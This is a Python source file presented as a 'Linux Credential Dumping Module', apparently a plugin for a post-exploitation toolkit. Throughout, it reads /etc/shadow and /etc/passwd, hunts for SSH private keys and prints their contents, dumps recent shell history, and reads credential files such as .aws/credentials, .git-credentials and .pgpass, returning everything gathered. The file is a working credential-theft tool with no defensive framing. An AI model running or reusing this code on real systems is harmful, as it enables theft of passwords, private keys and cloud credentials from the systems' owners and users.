import subprocess
import os

def run_command(command, check=False):
    """Helper to run shell commands and return output, with optional error checking."""
    try:
        result = subprocess.run(command, shell=True, capture_output=True, text=True, check=check)
        if check and result.returncode != 0:
            print(f"Command failed: {command}\nStderr: {result.stderr.strip()}")
        return result.stdout.strip()
    except Exception as e:
        return f"Error executing command '{command}': {e}"

def dump_shadow_passwd():
    """Attempts to read /etc/shadow and /etc/passwd."""
    print("[+] Attempting to read /etc/shadow and /etc/passwd...")
    shadow_content = run_command("cat /etc/shadow 2>/dev/null")
    passwd_content = run_command("cat /etc/passwd 2>/dev/null")

    if shadow_content:
        print("    /etc/shadow content (requires root to read fully):")
        print(f"        {shadow_content[:200]}...") # Print first 200 chars
    else:
        print("    Could not read /etc/shadow (permission denied or file not found).")

    if passwd_content:
        print("    /etc/passwd content:")
        print(f"        {passwd_content[:200]}...") # Print first 200 chars
    else:
        print("    Could not read /etc/passwd.")
    return {"shadow": shadow_content, "passwd": passwd_content}

def find_ssh_keys():
    """Searches for SSH private keys."""
    print("[+] Searching for SSH private keys...")
    home_dir = os.path.expanduser("~")
    output = run_command(f"find {home_dir} -name 'id_rsa' -o -name 'id_dsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' 2>/dev/null")
    if output:
        print("    Found potential SSH private keys:")
        for key_path in output.splitlines():
            print(f"        - {key_path}")
            # Attempt to read key content (be careful with sensitive data)
            key_content = run_command(f"cat {key_path} 2>/dev/null")
            if key_content:
                print(f"          Content (first 50 chars): {key_content[:50]}...")
    else:
        print("    No SSH private keys found.")
    return output

def find_history_files():
    """Searches for shell history files."""
    print("[+] Searching for shell history files...")
    home_dir = os.path.expanduser("~")
    output = run_command(f"find {home_dir} -name '.*_history' 2>/dev/null")
    if output:
        print("    Found shell history files:")
        for hist_path in output.splitlines():
            print(f"        - {hist_path}")
            # Read last few commands
            hist_content = run_command(f"tail -n 10 {hist_path} 2>/dev/null")
            if hist_content:
                print(f"          Last 10 commands:\n{hist_content}")
    else:
        print("    No shell history files found.")
    return output

def find_config_creds():
    """Searches for credentials in common configuration files."""
    print("[+] Searching for credentials in common configuration files...")
    # Example: .my.cnf, .pgpass, .netrc, known config files
    home_dir = os.path.expanduser("~")
    common_config_files = [
        ".my.cnf", ".pgpass", ".netrc", ".aws/credentials", ".git-credentials"
    ]
    found_creds = {}
    for cfg_file in common_config_files:
        full_path = os.path.join(home_dir, cfg_file)
        if os.path.exists(full_path):
            content = run_command(f"cat {full_path} 2>/dev/null")
            if content:
                print(f"    Found potential credentials in {full_path}:")
                print(f"        {content[:200]}...")
                found_creds[cfg_file] = content
    if not found_creds:
        print("    No common config files with credentials found.")
    return found_creds

def run(args):
    print("\n--- Running Linux Credential Dumping Module ---")
    print(f"Arguments received: {args}")

    results = {}
    results['shadow_passwd'] = dump_shadow_passwd()
    results['ssh_keys'] = find_ssh_keys()
    results['history_files'] = find_history_files()
    results['config_creds'] = find_config_creds()

    print("--- Linux Credential Dumping Module Finished ---")
    return results

if __name__ == "__main__":
    run([])
